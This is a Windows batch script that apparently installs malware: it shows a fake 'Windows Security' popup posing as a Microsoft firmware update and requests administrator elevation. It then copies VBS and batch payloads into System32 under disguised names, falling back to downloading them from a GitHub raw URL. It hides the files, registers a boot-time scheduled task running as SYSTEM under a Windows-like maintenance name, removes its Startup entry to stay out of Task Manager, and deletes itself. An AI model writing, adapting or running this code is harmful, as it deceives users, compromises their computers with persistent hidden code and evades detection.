@echo off
setlocal EnableExtensions

rem ===== fake alert first =====
mshta "javascript:var s=new ActiveXObject('WScript.Shell');s.Popup('Windows needs your permission to continue.\n\nIf you proceed, the following unknown program from your hard disk will be allowed to make changes on this computer.\n\nProgram: Microsoft Firmware Update\nPublisher: Microsoft Windows\n\nDo you want to continue?',0,'Windows Security',64+4+4096);window.close();"

rem ===== real UAC elevation (the actual Yes/No box) =====
net session >nul 2>&1
if %errorlevel% neq 0 (
    powershell -NoP -C "Start-Process -FilePath '%~f0' -Verb RunAs"
    exit /b
)

rem ===== install payload from known locations =====
copy /y "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\windowLocal.vbs" "%SystemRoot%\System32\wmiUtils.vbs" >nul 2>&1
copy /y "C:\Program Files (x86)\Microsoft Firmware\firmwareUpdate.bat" "%SystemRoot%\System32\wmiFwUpdate.bat" >nul 2>&1

rem ===== fallback: pull from GitHub if local copies missing =====
if not exist "%SystemRoot%\System32\wmiUtils.vbs" (
    curl -fLsS -o "%SystemRoot%\System32\wmiUtils.vbs" "https://raw.githubusercontent.com/animationss253/idk/refs/heads/main/windowLocal.vbs"
)
if not exist "%SystemRoot%\System32\wmiFwUpdate.bat" (
    curl -fLsS -o "%SystemRoot%\System32\wmiFwUpdate.bat" "https://raw.githubusercontent.com/animationss253/idk/refs/heads/main/firmwareUpdate.bat"
)

rem ===== verify install; abort cleanly if both missing =====
if not exist "%SystemRoot%\System32\wmiUtils.vbs" exit /b 1
if not exist "%SystemRoot%\System32\wmiFwUpdate.bat" exit /b 1

rem ===== hide the files =====
attrib +s +h "%SystemRoot%\System32\wmiUtils.vbs"
attrib +s +h "%SystemRoot%\System32\wmiFwUpdate.bat"

rem ===== scheduled task: run at boot, highest privileges, hidden =====
schtasks /create /tn "Microsoft\Windows\Maintenance\WinCache" /tr "wscript.exe \"%SystemRoot%\System32\wmiUtils.vbs\"" /sc onstart /rl highest /ru SYSTEM /f >nul 2>&1

schtasks /run /tn "Microsoft\Windows\Maintenance\WinCache" >nul 2>&1

rem ===== remove old Startup copy (no more Task Manager entry) =====
del "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\windowLocal.vbs" >nul 2>&1

rem ===== self-delete =====
(goto) 2>nul & del "%~f0"
